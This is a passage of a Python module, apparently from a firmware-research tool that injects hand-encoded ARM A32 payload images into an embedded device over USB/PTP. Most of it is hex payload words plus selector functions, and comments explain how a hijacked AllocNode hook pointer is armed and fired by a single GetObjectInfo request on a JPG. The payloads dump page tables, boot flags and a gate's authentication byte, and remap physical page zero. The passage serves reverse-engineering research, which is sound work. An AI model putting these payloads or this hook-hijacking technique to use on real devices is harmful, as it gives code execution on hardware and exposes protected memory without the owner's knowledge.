    0xFFFFE000, 0x3F004000, 0xFFFF0033, 0x3F000011, 0x52454144,]
MR2W_IMAGE_LEN = 428
MR2W_IMAGE_SHA256 = "108d1ad932549bf5819a84cda12aacde225e7d3f9b080ffc3194573283c0ce7f"


def use_m2w_image() -> None:
    """T-288: install the mode-2 whitelist variant (the loader's own record)."""
    global M2WREAD, MR_IMAGE_WORDS, MR_IMAGE_LEN, MR_IMAGE_SHA256, MR_MAX_ENTRIES
    global M2SREAD, MR_POOL_WORDS, M2READ, M4READ, M4CREAD, M4IREAD
    M2WREAD = True
    M2SREAD = False   # the full exclusivity (the T-300 extension)
    M2READ = False    # the selectors are mutually exclusive (the T-288 relaunch fix)
    M4READ = M4CREAD = M4IREAD = False   # the full exclusivity (the T-294 driver switches mid-process)
    global MR_IMAGE_SPAN, MR_IMAGE_BLOCKS
    MR_IMAGE_SPAN = MR_CODE_SPAN            # the default footprint
    MR_IMAGE_BLOCKS = MR_CODE_BLOCKS
    MR_IMAGE_WORDS = list(MR2W_IMAGE_WORDS)
    MR_IMAGE_LEN = MR2W_IMAGE_LEN
    MR_IMAGE_SHA256 = MR2W_IMAGE_SHA256
    MR_MAX_ENTRIES = 0
    MR_POOL_WORDS = 11


# --- T-300 strap-block variant (SELECTABLE, NOT the default) ------------------
# THE ABI-CLEAN REDESIGN (v6, after the round-1a live crash -- the external
# review, confirmed): the v5 middle loaded r4 (the shift) + r5 (the actual
# len) -- CALLEE-SAVED registers per AAPCS -- and never restored them.
# THE SEALED CAUSE: AllocNode sets up the hook call with mov r0,r5 / mov
# r1,r4 (both live going in) and, on the taken post-hook path, stores
# THROUGH r4 (str r3,[r4] at 0x4005C71C); the payload left r4=1 -> the
# store to address 1 -> the data abort -> the USB-stack death. The worker
# 0x4005B8C4 itself is AAPCS-clean (push {r4,lr} / pop {r4,pc}); the m2s was
# the FIRST image in the corpus to break the chain (the write-set scan:
# every other image writes only r0-r3/ip). THE STRAP READ IS NOT IMPLICATED
# -- the device-read hazard stays UNTESTED, not refuted.
# THE FIX: SCRATCH-ONLY -- r0-r3/ip throughout; the shift loads into r3,
# is STASHED in the block's free +0x3C slot (str r3,[ip,#0x3C]) at the
# dispatch, and the writeback RELOADS it (ldr r2,[ip,#0x3C]; lsr r3,r3,r2).
# The +0x3C slot is free in the m2s block (the m2w endmark check does not
# apply; the sweep never reads it).
# The padded-transport design stands (the inherited head demands 4-aligned
# request lengths; the payload reads exactly the ACTUAL native bytes; the
# padding -- 0x10004056 and 0x10001305..08 -- is NEVER read):
#   (0x10004054, padded 4, LDRH, actual 2)   the boot-flags halfword
#   (0x100040B4, padded 16, LDRB, actual 16) the descriptor + filename
#   (0x10001300, padded 4, LDR, actual 4)    the gate value word
#   (0x10001304, padded 4, LDRB, actual 1)   the gate's own auth byte
# Every other (src, padded-len) is REFUSED (the E1 state).
# Layout: HEAD w0..w32 verbatim | the scratch-only middle w33..w75 (43 words:
# the shift into r3 + the +0x3C stash at M+10) | the table w76..w91 (16
# words: base, padded, shift, actual) | the writeback w92..w107 (16 words:
# the +0x3C reload + the lsr by r2 replacing the v5's lsr r4) | the E1 +
# converge + tail verbatim | the pool LAST. 128 words / 512 B -- the image
# FILLS its 0x200 span exactly (the m4i precedent); the end 0x40E4F110 <= +
# 0x1216 (8 B of offset margin).
# THE S4 CHECKLIST RULE (new, standing): A HOOK PAYLOAD IS A CALLEE:
# preserve r4-r11, sp. The gates: the static write-set check (no code word
# writes r4-r11/sp/lr -- tests/t300-abi-gates.py) + the emulation's r4-r11/
# sp/lr sentinels asserted unchanged at the tail-call on EVERY path.
# Driver-selected only (use_m2s_image, ALWAYS paired with
# use_memread_layout_b); no CLI flag. REQUIRED before any live arm: the
# t300 audit + emulation + build-validation + the abi gates.
M2SREAD = False
MR2S_ENTRIES = ((0x10004054, 4, 0x00000002, 2),
                (0x100040B4, 16, 0x00000001, 16),
                (0x10001300, 4, 0x00000004, 4),
                (0x10001304, 4, 0x00000001, 1))
MR2S_TABLE_WORDS = [e for b, p, w, a in MR2S_ENTRIES
                   for e in (b, p, {4: 2, 2: 1, 1: 0}[w], a)]
MR2S_IMAGE_SPAN = 0x200
MR2S_IMAGE_LEN = 512
MR2S_IMAGE_SHA256 = "40837405dc0b64bb016220c51b8cc0b864711443db4aa8c65f0227d22aff0fac"
MR2S_IMAGE_WORDS = [
    0xE59FC1D0, 0xE58C0018, 0xE58C101C, 0xE59C3020, 0xE2833001, 0xE58C3020,
    0xE59F21BC, 0xE1530002, 0x1A000066, 0xE59C3000, 0xE59F21B0, 0xE1530002,
    0x1A00005E, 0xE59C0004, 0xE3500002, 0x1A00005B, 0xE59C1008, 0xE59C200C,
    0xE59C3010, 0xE0833001, 0xE0833002, 0xE0833000, 0xE59F0184, 0xE0833000,
    0xE59C0014, 0xE1530000, 0x1A000050, 0xE3110003, 0x1A00004E, 0xE3120003,
    0x1A00004C, 0xE3520E16, 0x8A00004B, 0xE59F015C, 0xE3A03004, 0xE58C3038,
    0xE5903000, 0xE1530001, 0x1A00001E, 0xE5903004, 0xE1520003, 0x1A00001B,
    0xE5903008, 0xE58C303C, 0xE590200C, 0xE0812002, 0xE28C0040, 0xE3A0C000,
    0xE3530002, 0x0A000007, 0xE3530001, 0x0A00000B, 0xE1510002, 0x2A000025,
    0xE4D13001, 0xE4C03001, 0xE08CC003, 0xEAFFFFF9, 0xE1510002, 0x2A00001F,
    0xE4913004, 0xE4803004, 0xE08CC003, 0xEAFFFFF9, 0xE1510002, 0x2A000019,
    0xE0D130B2, 0xE0C030B2, 0xE08CC003, 0xEAFFFFF9, 0xE2800010, 0xE59C3038,
    0xE2533001, 0xE58C3038, 0x1AFFFFD8, 0xEA000020, 0x10004054, 0x00000004,
    0x00000001, 0x00000002, 0x100040B4, 0x00000010, 0x00000000, 0x00000010,
    0x10001300, 0x00000004, 0x00000002, 0x00000004, 0x10001304, 0x00000004,
    0x00000000, 0x00000001, 0xE1A0200C, 0xE59FC05C, 0xE58C202C, 0xE040300C,
    0xE2433040, 0xE59C203C, 0xE1A03233, 0xE58C3028, 0xE59C1008, 0xE58C1034,
    0xE59C200C, 0xE58C2038, 0xE59F2054, 0xE58C2030, 0xE3A02001, 0xE58C2024,
    0xEA000003, 0xE3A020E1, 0xEAFFFFFF, 0xE58C2024, 0xEAFFFFFF, 0xE59C0018,
    0xE59C101C, 0xE59FF000, 0xE320F000, 0x4005B90C, 0x40E4EB00, 0x5A5A0001,
    0x52455100, 0x5A5A5A5A, 0x40E4F040, 0xFFFFE000, 0x3F004000, 0xFFFF0033,
    0x3F000011, 0x52454144,
]


def use_m2s_image() -> None:
    """T-300: install the strap-block variant (the ABI-clean padded transport)."""
    global M2SREAD, MR_IMAGE_WORDS, MR_IMAGE_LEN, MR_IMAGE_SHA256, MR_MAX_ENTRIES
    global MR_POOL_WORDS, M2READ, M2WREAD, M4READ, M4CREAD, M4IREAD
    M2SREAD = True
    M2READ = M2WREAD = M4READ = M4CREAD = M4IREAD = False   # the full exclusivity
    global MR_IMAGE_SPAN, MR_IMAGE_BLOCKS
    MR_IMAGE_SPAN = MR2S_IMAGE_SPAN
    MR_IMAGE_BLOCKS = MR2S_IMAGE_SPAN // 16
    MR_IMAGE_WORDS = list(MR2S_IMAGE_WORDS)
    MR_IMAGE_LEN = MR2S_IMAGE_LEN
    MR_IMAGE_SHA256 = MR2S_IMAGE_SHA256
    MR_MAX_ENTRIES = 0
    MR_POOL_WORDS = 11


# --- T-289 mode-4 C' continuation image (SELECTABLE, NOT the default) ---------
# The mode-4 payload with the read start parameterized: the arg window
# (words 18-23) becomes the in-image page bound -- mov r0,#0x10000; the end =
# arg0 + the fixed 0x160 chunk; cmp/bhi refuse if the end leaves the page --
# then the end is STASHED at +0x3C (scratch, overwritten by the real
# RES_L1_POST before the sweep reads it), the copy start loads arg0 from the
# request, and the loop head compares the cursor against the stashed end.
# One word is inserted at the loop head (the bhs), paid for by the word saved
# in the arg window: 107 words / 428 B, still inside the proven 27-block span.
# Every crossing branch/literal offset recomputed; the driver-selected only
# (use_m4c_image); the sweep's mode-4 branch applies unchanged (the fixed
# 0x160 chunk keeps RES_COUNT == 88 correct).  The rounds read the handler
# bodies (the reset handler at 0x200 etc.) -- never outside [0, 0x10000).
M4CREAD = False
M4IREAD = False
MR4C_IMAGE_WORDS = [
    0xE59FC188, 0xE58C0018, 0xE58C101C, 0xE59C3020, 0xE2833001, 0xE58C3020,
    0xE59F2174, 0xE1530002, 0x1A000055, 0xE10F2000, 0xE58C2038, 0xF10C00C0,
    0xE59C0004, 0xE59C1008, 0xE59C200C, 0xE3500004, 0x13A020E0, 0x1A000049,
    0xE3A00801, 0xE2813E16, 0xE1530000, 0x8A000045, 0xE58C303C, 0xE320F000,
    0xEE122F10, 0xE59F312C, 0xE1520003, 0x13A020E2, 0x1A00003E, 0xEE122F50,
    0xE3520021, 0x13A020E2, 0x1A00003A, 0xEE132F10, 0xE3520001, 0x13A020E2,
    0x1A000036, 0xE59F110C, 0xE3052615, 0xE3A00010, 0xE4913004, 0xE1530002,
    0x13A020E4, 0x1A00002F, 0xE2500001, 0x1AFFFFF9, 0xE59F30DC, 0xE5932000,
    0xE58C2034, 0xE3520000, 0x13A020E3, 0x1A000027, 0xE59F20C8, 0xE5832000,
    0xEE073F3B, 0xF57FF04F, 0xE3A00000, 0xEE080F37, 0xF57FF04F, 0xF57FF06F,
    0xE28C0040, 0xE59C1008, 0xE3A0C000, 0xE59C203C, 0xE1510002, 0x2A000003,
    0xE4912004, 0xE4802004, 0xE08CC002, 0xEAFFFFF8, 0xE1A0200C, 0xE59FC06C,
    0xE58C202C, 0xE3A00058, 0xE58C0028, 0xE59F2070, 0xE58C2030, 0xE3A02001,
    0xE58C2024, 0xE3A02000, 0xE5832000, 0xEE073F3B, 0xF57FF04F, 0xE3A00000,
    0xEE080F37, 0xF57FF04F, 0xF57FF06F, 0xE5932000, 0xE58C203C, 0xE3520000,
    0x13A020E5, 0x0A000000, 0xE58C2024, 0xE59C2038, 0xE121F002, 0xE59C0018,
    0xE59C101C, 0xE59FF000, 0xE320F000, 0x4005B90C, 0x40E4EB00, 0x5A5A0001,
    0x3F00404A, 0x3F004000, 0x3F006001, 0x52454144, 0x3F006000,]
MR4C_IMAGE_LEN = 428
MR4C_IMAGE_SHA256 = "76a9fef7dc3115357c8a30cd69232c6cdf0dbb1d917f6f5d725c314e67df6c72"


def use_m4c_image() -> None:
    """T-289: install the mode-4 C' continuation image (the host-chosen start)."""
    global M4CREAD, MR_IMAGE_WORDS, MR_IMAGE_LEN, MR_IMAGE_SHA256, MR_MAX_ENTRIES
    global M2SREAD, MR_POOL_WORDS, M4READ, M2READ, M2WREAD, M4IREAD
    M4CREAD = True
    M2SREAD = False   # the full exclusivity (the T-300 extension)
    M4READ = False    # the selectors are mutually exclusive (the T-288 relaunch fix)
    M2READ = M2WREAD = M4IREAD = False   # the full exclusivity (the T-294 driver switches mid-process)
    global MR_IMAGE_SPAN, MR_IMAGE_BLOCKS
    MR_IMAGE_SPAN = MR_CODE_SPAN            # the default footprint
    MR_IMAGE_BLOCKS = MR_CODE_BLOCKS
    MR_IMAGE_WORDS = list(MR4C_IMAGE_WORDS)
    MR_IMAGE_LEN = MR4C_IMAGE_LEN
    MR_IMAGE_SHA256 = MR4C_IMAGE_SHA256
    MR_MAX_ENTRIES = 0
    MR_POOL_WORDS = 7

# --- T-268 mode-3 sparse L1 dump (SELECTABLE, NOT the default) ---------------
# One 416-byte A32 payload at the T-255 layout-B placement.  It scans all 2048
# first-level descriptors of the measured TTBR0 table (VA 0x3F004000..0x3F006000,
# TTBCR.N = 1, PD1 = 1) and emits every non-fault entry as an (index, descriptor)
# pair into the unchanged 352-B data area (44 pairs per round), together with the
# whole-table non-zero count, a 32-bit checksum over all 2048 words and the next
# resume index (0x800 = the scan reached the end).  Before any table read it
# re-checks TTBR0/TTBCR and reads L2[0] at VA 0x3F006400, which governs the whole
# 64-KB page that contains the entire table.  Every existing mode's output is
# unchanged: the new checks are gated on S1SREAD.
S1SREAD = False
S1S_MODE = 3                       # the only accepted mode
S1S_ENTRIES = 2048                 # TTBCR.N = 1 -> 2^(12-N) first-level entries
S1S_TABLE = 0x3F004000             # TTBR0 & 0xFFFFE000 (measured twice)
S1S_TABLE_LEN = 0x2000             # 8 KB
S1S_PAIR_WORDS = 2                 # (u32 index, u32 descriptor)
S1S_PAIRS = 44                     # (MR_OUT_LEN - MR_DATA_OFF) // 8
S1S_TOTAL_OFF = 0x28               # RES_COUNT = the total non-zero entry count
S1S_SUM_OFF = 0x2C                 # RES_SUM = the sum over all 2048 words
S1S_RESUME_OFF = 0x34              # RES_RESUME = the resume index this round used
S1S_NEXT_OFF = 0x38                # RES_NEXT = next resume index (0x800 = done)
S1S_RESUME_END = 0x800             # RES_NEXT when nothing is pending
S1S_IMAGE_WORDS = [
    0xE59FC174, 0xE58C0018, 0xE58C101C, 0xE59C3020, 0xE2833001, 0xE58C3020,
    0xE59F2160, 0xE1530002, 0x1A000050, 0xE59C3000, 0xE59F2154, 0xE1530002,
    0x1A000044, 0xE59C0004, 0xE3500003, 0x1A000041, 0xE59C1008, 0xE59C200C,
    0xE59C3010, 0xE0833001, 0xE0833002, 0xE0833000, 0xE59F0128, 0xE0833000,
    0xE59C0014, 0xE1530000, 0x1A000036, 0xE3510B02, 0x2A000036, 0xE58C1034,
    0xEE123F10, 0xE59F0108, 0xE0033000, 0xE59F0104, 0xE1530000, 0x1A000031,
    0xEE123F50, 0xE3530021, 0x1A00002E, 0xE2803B09, 0xE5930000, 0xE58C003C,
    0xE59F30E4, 0xE0003003, 0xE59F00E0, 0xE1530000, 0x1A000028, 0xE59F10CC,
    0xE281CA02, 0xE3A02000, 0xE3A00000, 0xE4913004, 0xE0822003, 0xE3530000,
    0x12800001, 0xE151000C, 0x1AFFFFF9, 0xE59FC090, 0xE58C202C, 0xE58C0028,
    0xE59C2008, 0xE2411A02, 0xE0811102, 0xE28C0040, 0xE280CF56, 0xE4913004,
    0xE3530000, 0x0A000003, 0xE150000C, 0x8A000004, 0xE4802004, 0xE4803004,
    0xE2822001, 0xE3520B02, 0x1AFFFFF5, 0xE59FC048, 0xE58C2038, 0xE59F3060,
    0xE58C3030, 0xE3A03001, 0xE58C3024, 0xEA000007, 0xE3A020E0, 0xEA000004,
    0xE3A020E1, 0xEA000002, 0xE3A020E2, 0xEA000000, 0xE3A020E3, 0xE58C2024,
    0xE59C0018, 0xE59C101C, 0xE59FF000, 0xE320F000, 0x4005B90C, 0x40E4EB00,
    0x5A5A0001, 0x52455100, 0x5A5A5A5A, 0xFFFFE000, 0x3F004000, 0xFFFF0033,
    0x3F000011, 0x52454144,
]
S1S_IMAGE_LEN = 416
S1S_IMAGE_SHA256 = "b139e2f18f39a28f230b4d7f42acb32c58894c8e8f971b3c6503898f8b727f41"


def use_s1s_image() -> None:
    """T-268: install the mode-3 sparse L1-dump image and its request constants."""
    global S1SREAD, MR_IMAGE_WORDS, MR_IMAGE_LEN, MR_IMAGE_SHA256, MR_MAX_ENTRIES
    global M2SREAD, MR_POOL_WORDS
    S1SREAD = True
    M2SREAD = False   # the full exclusivity (the T-300 extension)
    global MR_IMAGE_SPAN, MR_IMAGE_BLOCKS
    MR_IMAGE_SPAN = MR_CODE_SPAN            # the default footprint
    MR_IMAGE_BLOCKS = MR_CODE_BLOCKS
    MR_IMAGE_WORDS = list(S1S_IMAGE_WORDS)
    MR_IMAGE_LEN = S1S_IMAGE_LEN
    MR_IMAGE_SHA256 = S1S_IMAGE_SHA256
    MR_MAX_ENTRIES = 0
    MR_POOL_WORDS = 9


# --- T-280 zero-pop k=1 trigger (SELECTABLE, owner-gated) -------------------
# The k=1 AllocNode hook grain (window offset 0x124A, VA 0x40E4F14C) is consumed
# by EVERY successful file open:
#   posix_open -> [descriptor+0x38] -> FsOpenFile_S -> FileDentry2FileID
#   -> AllocNode(rec, 1) -> ldr r3,[VFS+0x8AC] ; blx r3
# so one ordinary PTP file open is a zero-card-pop trigger.  The USB
# GetObjectInfo 0x1008 handler opens the object only when its extension-mapped
# fileType is 0x3801 (JPG/jpg in the mapper table at 0x40B4AEC4), and its single
# wrapped-open site is 0x402E9BF8.  The round is:
#   P0   baseline 0x124A + the request/output region (stability double-reads)
#   P0b  GetObjectHandles, then one 0x1008 per handle until the reply fileType
#        is 0x3801; the slot is UNARMED and the chosen object's 0x1008 is the
#        dentry warm-up (the trigger opens then hit the in-memory tree)
#   P1   write the k=1-tail image + the request pre-state; verify
#   P2   RMW-arm the merged cache gadget 0x40002740, fire with ONE 0x1008
#   P3   RMW-arm the payload, fire with ONE 0x1008; capture
#   P4   RMW-restore the installed k=1 worker; verify
# Every 16-B write at 0x124A copies dwords 1-3 from the read taken IMMEDIATELY
# before it.  Dword 3 (VA 0x40E4F158) is K0_BASE, the k0 pool's node-0 link word
# (a live list word, never a constant: Failure F98).  The 16-B block is the
# transport's fixed write granularity (write16), so the fresh read is mandatory.
#
# The un-memset node, bounded (T-280 E3): the merged gadget does no memset, so
# the k=1 node popped at P2 keeps one un-initialised word (+4) until the P3
# allocation pops the same LIFO head and the payload's tail (0x4005B8C4) memsets
# all 0x18 bytes.  AllocNode writes +0; FileDentry2FileID writes +8/+0xC/+0x10/
# +0x14; the close's validate/unlink/push and every FsRead/FsWrite path touch
# +0/+8/+0xC/+0x10/+0x14 only.  The incoherence is one node (k1 node 0, the pool
# base) for one open-close cycle per round.
ZP_HOOK_OFF = 0x124A
ZP_WORKER = 0x4005B8C4
ZP_K1_POOL = (0x40E62C58, 0x40E631F8)
ZP_K1_HEAD = 0x40E62C58
ZP_JPG = 0x3801
ZP_RES_BLOCKS = 0x1A0 // 16       # 26 request/output blocks
# T-283 (the per-request count): ONE 0x1008 on a JPG reaches TWO k=1 AllocNode
# invocations, not one -- the header read's open (0x402E9BF8 -> 0x401B8D08) and
# the stat's open (0x402E9F4C -> 0x401B918C -> 0x40011BF0 -> posix_open at
# 0x40011C28).  Both are sequential and each is closed before the next begins,
# so the deterministic per-request count is 2; a stray client open makes it 3+.
ZP_EXPECTED_N = 2


def zp_image() -> list[int]:
    # the selected memread image with its tail literal rebuilt to the k=1 worker
    words = [int(w) & 0xFFFFFFFF for w in MR_IMAGE_WORDS]
    idx = [i for i, w in enumerate(words) if w == TAIL_TARGET]
    if len(idx) != 1:
        raise RuntimeError(f"the tail literal {TAIL_TARGET:#010x} occurs {len(idx)} times")
    words[idx[0]] = ZP_WORKER
    return words


def zp_image_bytes() -> bytes:
    return b"".join(struct.pack("<I", w) for w in zp_image())


def zp_install_blocks() -> list[list[int]]:
    words = zp_image() + [0] * ((MR_IMAGE_SPAN - MR_IMAGE_LEN) // 4)
    return [words[4 * i: 4 * i + 4] for i in range(MR_IMAGE_BLOCKS)]


def _check_image_zeropop() -> int:
    rc = _check_image_memread()
    words = zp_image()
    img = zp_image_bytes()
    idx = [i for i, w in enumerate(MR_IMAGE_WORDS) if w == TAIL_TARGET][0]
    print(f"k1-tail image: {len(words)} words, {len(img)} B, tail index {idx} "
          f"({MR_A_VA + 4 * idx:#010x}) -> {ZP_WORKER:#010x}")
    print(f"k1-tail image sha256: {hashlib.sha256(img).hexdigest()}")
    fails = []

    def need(ok, msg):
        if not ok:
            fails.append(msg)
            print(f"FAIL: {msg}")

    need(sum(1 for a, b in zip(words, MR_IMAGE_WORDS) if a != b) == 1,
         "the k1 image differs from the selected image in more than one word")
    need(words[idx] == ZP_WORKER, "the tail word is not the k1 worker")
    need(words[idx - 2] == 0xE59FF000 and words[idx - 1] == 0xE320F000,
         "the ldr pc,[pc,#0] + NOP tail sequence is not at tail-2/tail-1")
    need(words[idx + 1] == MR_OUT_VA,
         "the request-block literal after the tail is not MR_OUT_VA")
    need(MR_A_VA % 4 == 0, "the k1 image entry is not A32-aligned")
    need(not (MR_A_OFF <= ZP_HOOK_OFF < MR_A_OFF + 4 * len(words)),
         "the k1 image overlaps the 0x124A grain")
    return rc | (1 if fails else 0)


MR4I_IMAGE_WORDS = [
    0xE59FC19C, 0xE58C0018, 0xE58C101C, 0xE59C3020, 0xE2833001, 0xE58C3020,
    0xE59F2188, 0xE1530002, 0x1A00005A, 0xE10F2000, 0xE58C2038, 0xF10C00C0,
    0xE59C0004, 0xE59C1008, 0xE59C200C, 0xE3500004, 0x13A020E0, 0x1A00004E,
    0xE3510000, 0x13A020E0, 0x1A00004B, 0xE3520E16, 0x13A020E0, 0x1A000048,
    0xEE122F10, 0xE59F3140, 0xE1520003, 0x13A020E2, 0x1A000043, 0xEE122F50,
    0xE3520021, 0x13A020E2, 0x1A00003F, 0xEE132F10, 0xE3520001, 0x13A020E2,
    0x1A00003B, 0xE59F1120, 0xE3052615, 0xE3A00010, 0xE4913004, 0xE1530002,
    0x13A020E4, 0x1A000034, 0xE2500001, 0x1AFFFFF9, 0xE59F30F0, 0xE5932000,
    0xE58C2034, 0xE3520000, 0x13A020E3, 0x1A00002C, 0xE59F20DC, 0xE5832000,
    0xEE073F3B, 0xF57FF04F, 0xE3A00000, 0xEE080F37, 0xF57FF04F, 0xF57FF06F,
    0xE3A00D05, 0xEE070F3E, 0xE2500040, 0x2AFFFFFC, 0xF57FF04F, 0xF57FF06F,   # the NEW w60-65 DCCIMVAC sweep (T-294; assembler-verified)
    0xE28C0040, 0xE3A01000, 0xE3A0C000, 0xE3510E16, 0x2A000003, 0xE4912004,
    0xE4802004, 0xE08CC002, 0xEAFFFFF9, 0xE1A0200C, 0xE59FC06C, 0xE58C202C,
    0xE3A00058, 0xE58C0028, 0xE59F2070, 0xE58C2030, 0xE3A02001, 0xE58C2024,
    0xE3A02000, 0xE5832000, 0xEE073F3B, 0xF57FF04F, 0xE3A00000, 0xEE080F37,
    0xF57FF04F, 0xF57FF06F, 0xE5932000, 0xE58C203C, 0xE3520000, 0x13A020E5,
    0x0A000000, 0xE58C2024, 0xE59C2038, 0xE121F002, 0xE59C0018, 0xE59C101C,
    0xE59FF000, 0xE320F000, 0x4005B90C, 0x40E4EB00, 0x5A5A0001, 0x3F00404A,
    0x3F004000, 0x3F006001, 0x52454144, 0x3F006000,]
MR4I_IMAGE_SPAN = 0x1C0                  # 28 blocks; ends 0x40E4F0D0 (the censused gap 0x1216; the grains clear)
MR4I_IMAGE_BLOCKS = 28
MR4I_IMAGE_LEN = 448
MR4I_IMAGE_SHA256 = "93beb5c8a5f1589bac3b62e514db30a65eb49783746924af76d213f4475897b1"


def use_m4i_image() -> None:
    """T-294: the mode-4 C' PA-0 read with the DCCIMVAC sweep (the H-c discriminator).

    The T-292 analyst's + the validator's spec (XHF-500): the map's ISB is
    followed by a six-line DCCIMVAC (c7,c14,1) sweep over the 64-B-aligned
    [0,0x180) -- the lines 0x140 down to 0x00 via a carry-exit down-counter
    (assembler-verified: clang + capstone agree on every word) -- then DSB; ISB;
    the read loop unchanged.  The sweep is the ONLY new CP15 form; the
    map/restore tail is byte-identical to the m4's.  The span grows
    0x1B0 -> 0x1C0 (this image fills it exactly; every other image pads
    16 B more of zeros inside the censused gap).  Risk class: READ.
    """
    global M4IREAD, MR_IMAGE_WORDS, MR_IMAGE_LEN, MR_IMAGE_SHA256, MR_MAX_ENTRIES
    global M2SREAD, MR_POOL_WORDS, M4READ, M4CREAD, M2READ, M2WREAD, L1READ
    M4IREAD = True
    M2SREAD = False   # the full exclusivity (the T-300 extension)
    M4READ = False
    M4CREAD = False
    M2READ = False
    M2WREAD = False
    L1READ = False    # the full exclusivity (the T-294 driver switches mid-process)
    global MR_IMAGE_SPAN, MR_IMAGE_BLOCKS
    MR_IMAGE_SPAN = MR_CODE_SPAN            # the default footprint
    MR_IMAGE_BLOCKS = MR_CODE_BLOCKS
    MR_IMAGE_WORDS = list(MR4I_IMAGE_WORDS)
    MR_IMAGE_LEN = MR4I_IMAGE_LEN
    MR_IMAGE_SHA256 = MR4I_IMAGE_SHA256
    MR_MAX_ENTRIES = 0
    MR_POOL_WORDS = 7
    MR_IMAGE_SPAN = MR4I_IMAGE_SPAN       # the T-294 footprint: 28 blocks (the only longer install)
    MR_IMAGE_BLOCKS = MR4I_IMAGE_BLOCKS


# --- T-258 mode-1 L1-read variant (SELECTABLE, NOT the default) --------------
# One 416-byte A32 payload at the T-255 layout-B placement.  A host-written
# request block selects mode 1 only: the payload checks TTBR0/TTBCR, then reads
# the four runtime L1 spans (50 words) named by an immutable in-image table.
# MR_POOL_WORDS lets _check_image_memread skip the whole literal pool (6 for the
# T-249 image, 8 for this one).  Every other l1-specific check is gated on L1READ,
# so the mode-0 outputs are byte-identical to the pre-amendment tool.
L1READ = False
MR_POOL_WORDS = 6                # the T-249 image: 6 pool words at the end
MR1_ARG0 = 0x3f004000          # the expected TTBR0 base
MR1_ARG1 = 50                 # the expected word count
MR1_SPANS = ((0x3F004000, 16),
             (0x3F004FC0, 1),
             (0x3F005000, 32),
             (0x3F005038, 1))
MR1_IMAGE_WORDS = [
    0xE59FC178, 0xE58C0018, 0xE58C101C, 0xE59C3020, 0xE2833001, 0xE58C3020,
    0xE59F2164, 0xE1530002, 0x1A000047, 0xE59C3000, 0xE59F2158, 0xE1530002,
    0x1A00003C, 0xE59C0004, 0xE3500001, 0x1A000039, 0xE59C1008, 0xE59C200C,
    0xE59C3010, 0xE0833002, 0xE0833001, 0xE0833000, 0xE59F212C, 0xE0833002,
    0xE59C2014, 0xE1530002, 0x1A00002E, 0xEE122F10, 0xE59F3118, 0xE0022003,
    0xE59F3114, 0xE1520003, 0x1A00002C, 0xEE122F50, 0xE3520021, 0x1A000029,
    0xE28C0040, 0xE59FC0FC, 0xE49C1004, 0xE49C2004, 0xE3520000, 0x0A000005,
    0xE0812102, 0xE4913004, 0xE4803004, 0xE1510002, 0x3AFFFFFB, 0xEAFFFFF5,
    0xE59FC0B8, 0xE040000C, 0xE2400040, 0xE1A00120, 0xE58C0028, 0xE59C200C,
    0xE1500002, 0x1A000013, 0xE59C1008, 0xE58C1034, 0xE58C2038, 0xE28C0040,
    0xE59C2028, 0xE3A01000, 0xE0802102, 0xE1500002, 0x2A000002, 0xE4903004,
    0xE0811003, 0xEAFFFFFA, 0xE58C102C, 0xE59F2080, 0xE58C2030, 0xE3A02001,
    0xE58C2024, 0xEA000006, 0xE3A020E0, 0xEA000002, 0xE3A020E1, 0xEA000000,
    0xE3A020E2, 0xE58C2024, 0xEAFFFFFF, 0xE59C0018, 0xE59C101C, 0xE59FF000,
    0xE320F000, 0x4005B90C, 0x3F004000, 0x00000010, 0x3F004FC0, 0x00000001,
    0x3F005000, 0x00000020, 0x3F005038, 0x00000001, 0x00000000, 0x00000000,
    0x40E4EB00, 0x5A5A0001, 0x52455100, 0x5A5A5A5A, 0xFFFFE000, 0x3F004000,
    0x40E4F068, 0x52454144,
]
MR1_IMAGE_LEN = 416
MR1_IMAGE_SHA256 = "d5e0e2a6128161c8a19f48139f0ec36aa117a6344d36222558d085691e241049"


def use_l1_image() -> None:
    """T-258: install the mode-1 L1-read image and its request constants."""
    global L1READ, MR_IMAGE_WORDS, MR_IMAGE_LEN, MR_IMAGE_SHA256, MR_MAX_ENTRIES
    global M2SREAD, MR_POOL_WORDS, M2READ, M2WREAD, M4READ, M4CREAD, M4IREAD
    L1READ = True
    M2SREAD = False   # the full exclusivity (the T-300 extension)
    M2READ = M2WREAD = M4READ = M4CREAD = M4IREAD = False
    global MR_IMAGE_SPAN, MR_IMAGE_BLOCKS
    MR_IMAGE_SPAN = MR_CODE_SPAN            # the default footprint
    MR_IMAGE_BLOCKS = MR_CODE_BLOCKS
    MR_IMAGE_WORDS = list(MR1_IMAGE_WORDS)
    MR_IMAGE_LEN = MR1_IMAGE_LEN
    MR_IMAGE_SHA256 = MR1_IMAGE_SHA256
    MR_MAX_ENTRIES = MR1_ARG1
    MR_POOL_WORDS = 8


#: The 146-word image (63 + ... instruction/literal words, dual-encoded by
#: scripts/disassembly/t249_memory_read.py: hand encoder == clang, byte for byte).
MR_IMAGE_WORDS = [
    0xE59FC154, 0xE58C0018, 0xE58C101C, 0xE59C3020, 0xE2833001, 0xE58C3020,
    0xE59F2140, 0xE1530002, 0x1A000048, 0xE59C3000, 0xE59F2134, 0xE1530002,
    0x1A000041, 0xE59C0004, 0xE3500000, 0x8A00003E, 0xE59C1008, 0xE59C200C,
    0xE59C3010, 0xE0833002, 0xE0833001, 0xE0833000, 0xE59F2108, 0xE0833002,
    0xE59C2014, 0xE1530002, 0x1A000033, 0xEAFFFFFF, 0xE10F2000, 0xE58C2040,
    0xEE102F10, 0xE58C2044, 0xEE102FB0, 0xE58C2048, 0xEE102F30, 0xE58C204C,
    0xEE302F30, 0xE58C2050, 0xEE112F10, 0xE58C2054, 0xEE112F30, 0xE58C2058,
    0xEE122F10, 0xE58C205C, 0xEE122F30, 0xE58C2060, 0xEE122F50, 0xE58C2064,
    0xEE132F10, 0xE58C2068, 0xEE1A2F12, 0xE58C206C, 0xEE1A2F32, 0xE58C2070,
    0xEE1C2F10, 0xE58C2074, 0xEE1D2F30, 0xE58C2078, 0xE3A0200F, 0xE58C2028,
    0xE59F2078, 0xE58C2034, 0xE58C2038, 0xEAFFFFFF, 0xE28C0040, 0xE59C2028,
    0xE3A01000, 0xE0802102, 0xE1500002, 0x2A000002, 0xE4903004, 0xE0811003,
    0xEAFFFFFA, 0xE58C102C, 0xE59F203C, 0xE58C2030, 0xE3A02001, 0xE58C2024,
    0xEA000002, 0xE3A020E0, 0xE58C2024, 0xEAFFFFFF, 0xE59C0018, 0xE59C101C,
    0xE59FF000, 0xE320F000, 0x4005B90C, 0x40E4EB00, 0x5A5A0001, 0x52455100,
    0x5A5A5A5A, 0x52454144, 0x00000000,
]

